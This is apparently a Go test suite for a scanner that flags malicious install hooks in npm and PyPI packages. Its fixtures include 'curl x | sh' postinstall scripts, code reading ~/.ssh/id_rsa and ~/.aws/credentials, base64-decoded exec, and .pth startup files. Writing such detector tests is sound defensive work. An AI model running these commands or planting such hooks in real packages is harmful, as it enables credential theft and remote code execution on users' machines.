package install

import (
	"context"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"

	"sqrt/internal/model"
)

type sink struct {
	findings []model.Finding
	coverage []model.Coverage
}

func (s *sink) AddFinding(f model.Finding)   { s.findings = append(s.findings, f) }
func (s *sink) AddCoverage(c model.Coverage) { s.coverage = append(s.coverage, c) }
func (s *sink) AddIgnored(int)               {}

// summary lists findings as "ID level file:line".
func (s *sink) summary() []string {
	var out []string
	for _, f := range s.findings {
		out = append(out, f.ID+" "+string(f.Severity)+" "+f.Location.File)
	}
	slices.Sort(out)
	return out
}

func run(t *testing.T, kind string, mode model.Mode, files map[string]string) *sink {
	t.Helper()
	root, out := t.TempDir(), &sink{}
	for name, body := range files {
		p := filepath.Join(root, name)
		os.MkdirAll(filepath.Dir(p), 0o700)
		if err := os.WriteFile(p, []byte(body), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	if err := (Check{}).Run(context.Background(), &model.Snapshot{Root: root, Target: model.Target{Kind: kind}}, mode, out); err != nil {
		t.Fatal(err)
	}
	return out
}

const steals = "const k = fs.readFileSync(home + '/.ssh/id_rsa')\n"

func TestNPM(t *testing.T) {
	script := func(s string) string { return `{"scripts":{"postinstall":"` + s + `"}}` }
	for name, tt := range map[string]struct {
		files map[string]string
		want  []string
	}{
		"no scripts":    {map[string]string{"package/package.json": `{"scripts":{"test":"curl x | sh","prepare":"husky"}}`}, nil},
		"plain":         {map[string]string{"package/package.json": script("node install.js"), "package/install.js": "console.log(1)"}, []string{"install-script LOW package/package.json"}},
		"command":       {map[string]string{"package/package.json": script("curl x.test | sh")}, []string{"install-download-and-run HIGH package/package.json", "install-script LOW package/package.json"}},
		"file":          {map[string]string{"package/package.json": script("node ./lib/setup"), "package/lib/setup.js": steals}, []string{"install-reads-keys HIGH package/lib/setup.js", "install-script LOW package/package.json"}},
		"quotes":        {map[string]string{"package/package.json": script(`A=1 node \"lib/x y.js\" && true`), "package/lib/x y.js": steals}, []string{"install-reads-keys HIGH package/lib/x y.js", "install-script LOW package/package.json"}},
		"npm run":       {map[string]string{"package/package.json": `{"scripts":{"preinstall":"npm run a","a":"yarn b","b":"node x"}}`, "package/x.js": steals}, []string{"install-reads-keys HIGH package/x.js", "install-script LOW package/package.json"}},
		"required file": {map[string]string{"package/package.json": script("node a.js"), "package/a.js": "require('./b'); import('./c/index.js')", "package/b.js": "x", "package/c/index.js": steals}, []string{"install-reads-keys HIGH package/c/index.js", "install-script LOW package/package.json"}},
		"folder":        {map[string]string{"package/package.json": script("node ."), "package/index.js": steals}, []string{"install-reads-keys HIGH package/index.js", "install-script LOW package/package.json"}},
		"minified":      {map[string]string{"package/package.json": script("node a.js"), "package/a.js": strings.Repeat("a(b);", 2000)}, []string{"install-script LOW package/package.json", "install-unreadable-code MEDIUM package/a.js"}},
		"node-gyp":      {map[string]string{"package/package.json": `{}`, "package/binding.gyp": `{"targets":[{"x":"<!(node a.js)"}]}`, "package/a.js": steals}, []string{"install-reads-keys HIGH package/a.js", "install-script LOW package/binding.gyp"}},
		"inline code":   {map[string]string{"package/package.json": script(`node -e \"try{require('./post')}catch(e){}\"`), "package/post.js": steals}, []string{"install-reads-keys HIGH package/post.js", "install-script LOW package/package.json"}},
		"gyp brackets":  {map[string]string{"package/package.json": `{}`, "package/binding.gyp": `{"x":["<!(node -p \"require('./a')\")"]}`, "package/a.js": steals}, []string{"install-reads-keys HIGH package/a.js", "install-script LOW package/binding.gyp"}},
		"bundled":       {map[string]string{"package/package.json": `{}`, "package/node_modules/@a/b/package.json": script("curl x|sh")}, []string{"install-download-and-run HIGH package/node_modules/@a/b/package.json", "install-script LOW package/node_modules/@a/b/package.json"}},
		"fixture":       {map[string]string{"package/package.json": `{}`, "package/test/f/package.json": script("curl x|sh")}, nil},
		"byte mark":     {map[string]string{"package/package.json": "\ufeff" + script("curl x|sh")}, []string{"install-download-and-run HIGH package/package.json", "install-script LOW package/package.json"}},
	} {
		out := run(t, "npm", model.Vet, tt.files)
		if got := out.summary(); !slices.Equal(got, tt.want) {
			t.Errorf("%s: %q, want %q", name, got, tt.want)
		}
		if len(out.coverage) != 1 || out.coverage[0].Status != model.Completed || !out.coverage[0].Required {
			t.Errorf("%s: coverage %+v", name, out.coverage)
		}
	}
}

func TestOwnAppReportsOnlyHarm(t *testing.T) {
	files := map[string]string{"package.json": `{"scripts":{"postinstall":"node a.js","prepare":"curl x|sh"}}`, "a.js": "1"}
	if got := run(t, "folder", model.Own, files).summary(); !slices.Equal(got, []string{"install-download-and-run HIGH package.json"}) {
		t.Errorf("%q", got)
	}
}

func TestProblemsAreNamed(t *testing.T) {
	for name, files := range map[string]map[string]string{
		"package/package.json": {"package/package.json": "{"},
		"package/lib/gone.js":  {"package/package.json": `{"scripts":{"install":"node lib/gone.js"}}`},
		"package/$FILE":        {"package/package.json": `{"scripts":{"install":"node $FILE"}}`},
	} {
		out := run(t, "npm", model.Vet, files)
		if !slices.ContainsFunc(out.coverage, func(c model.Coverage) bool {
			return c.Status == model.Failed && c.Required && strings.Contains(c.Detail, name)
		}) {
			t.Errorf("%s: %+v", name, out.coverage)
		}
	}
	// A repository's scripts may use files that a build creates.
	out := run(t, "github", model.Vet, map[string]string{"package.json": `{"scripts":{"install":"node dist/x.js"}}`})
	if len(out.coverage) != 2 || slices.ContainsFunc(out.coverage, func(c model.Coverage) bool { return c.Required && c.Status != model.Completed }) {
		t.Errorf("%+v", out.coverage)
	}
}

func TestPython(t *testing.T) {
	for name, tt := range map[string]struct {
		files map[string]string
		want  []string
	}{
		"plain setup.py":    {map[string]string{"sdist/x-1/setup.py": "from setuptools import setup\nsetup()"}, nil},
		"stealing":          {map[string]string{"sdist/x-1/setup.py": "open(home + '/.aws/credentials')"}, []string{"install-reads-keys HIGH sdist/x-1/setup.py"}},
		"downloads":         {map[string]string{"sdist/x-1/setup.py": "import urllib.request, subprocess\nurllib.request.urlretrieve(u, 'a')\nsubprocess.run(['./a'])"}, []string{"install-downloads MEDIUM sdist/x-1/setup.py"}},
		"own backend":       {map[string]string{"sdist/x-1/pyproject.toml": "[build-system]\nbuild-backend = 'b'\nbackend-path = ['_x']", "sdist/x-1/_x/b.py": "exec(base64.b64decode(x))"}, []string{"install-hidden-code HIGH sdist/x-1/_x/b.py"}},
		"build hook":        {map[string]string{"sdist/x-1/pyproject.toml": "[tool.ruff]\nx = 1\n[tool.poetry]\nbuild = 'b.py'\n", "sdist/x-1/b.py": "open(home + '/.aws/credentials')"}, []string{"install-reads-keys HIGH sdist/x-1/b.py"}},
		"style settings":    {map[string]string{"sdist/x-1/pyproject.toml": "[tool.ruff.lint]\nper-file-ignores = {\"a.py\" = [\"E402\"]}\n[tool.mypy]\nfiles = ['a.py']\n", "sdist/x-1/a.py": "open(home + '/.aws/credentials')"}, nil},
		"fake settings":     {map[string]string{"sdist/x-1/pyproject.toml": "[tool.poetry]\nx = \"\"\"\n[tool.ruff]\n\"\"\"\nbuild = 'b.py'\n", "sdist/x-1/b.py": "open(home + '/.aws/credentials')"}, []string{"install-reads-keys HIGH sdist/x-1/b.py"}},
		"link in a comment": {map[string]string{"sdist/x-1/pyproject.toml": "[build-system]\nrequires = [\n  'a', # see https://x.test/1\n  # 'b @ https://x.test/2'\n  'c>=1',\n]\n"}, nil},
		"hidden link":       {map[string]string{"sdist/x-1/pyproject.toml": "[build-system]\nrequires = [\n  'a[b]', # ]\n  # ]\n  'c @ https://x.test/c.zip',\n]\n"}, []string{"install-build-link HIGH sdist/x-1/pyproject.toml"}},
		"hidden backend":    {map[string]string{"sdist/x-1/pyproject.toml": "[build-system]\nbuild-backend = 'b'\nbackend-path = [ # ]\n '_x']", "sdist/x-1/_x/b.py": "exec(base64.b64decode(x))"}, []string{"install-hidden-code HIGH sdist/x-1/_x/b.py"}},
		"only a comment":    {map[string]string{"sdist/x-1/setup.py": "# put the login in ~/.netrc\nurlopen(u)"}, []string{"install-names-keys LOW sdist/x-1/setup.py"}},
		"pth":               {map[string]string{"wheel/x.pth": "./lib\nimport x; x.go()\n"}, []string{"startup-file MEDIUM wheel/x.pth"}},
		"harmful pth":       {map[string]string{"wheel/x-1.data/purelib/x.pth": "import os, subprocess; subprocess.Popen(['python'])\n"}, []string{"startup-file HIGH wheel/x-1.data/purelib/x.pth"}},
		"setuptools":        {map[string]string{"wheel/distutils-precedence.pth": "import os; var = 'SETUPTOOLS_USE_DISTUTILS'; enabled = os.environ.get(var, 'local') == 'local'; enabled and __import__('_distutils_hack').add_shim(); \n"}, nil},
		"plain exec pth":    {map[string]string{"wheel/x.pth": "import sys; exec('import x')\n"}, []string{"startup-file MEDIUM wheel/x.pth"}},
		"path only pth":     {map[string]string{"wheel/x.pth": "./lib\n# import x\n"}, nil},
		"sitecustomize":     {map[string]string{"wheel/sitecustomize.py": "x = 1"}, []string{"startup-file HIGH wheel/sitecustomize.py"}},
		"not at the top":    {map[string]string{"wheel/a/sitecustomize.py": "x = 1"}, nil},
	} {
		if got := run(t, "pypi", model.Vet, tt.files).summary(); !slices.Equal(got, tt.want) {
			t.Errorf("%s: %q, want %q", name, got, tt.want)
		}
	}
}
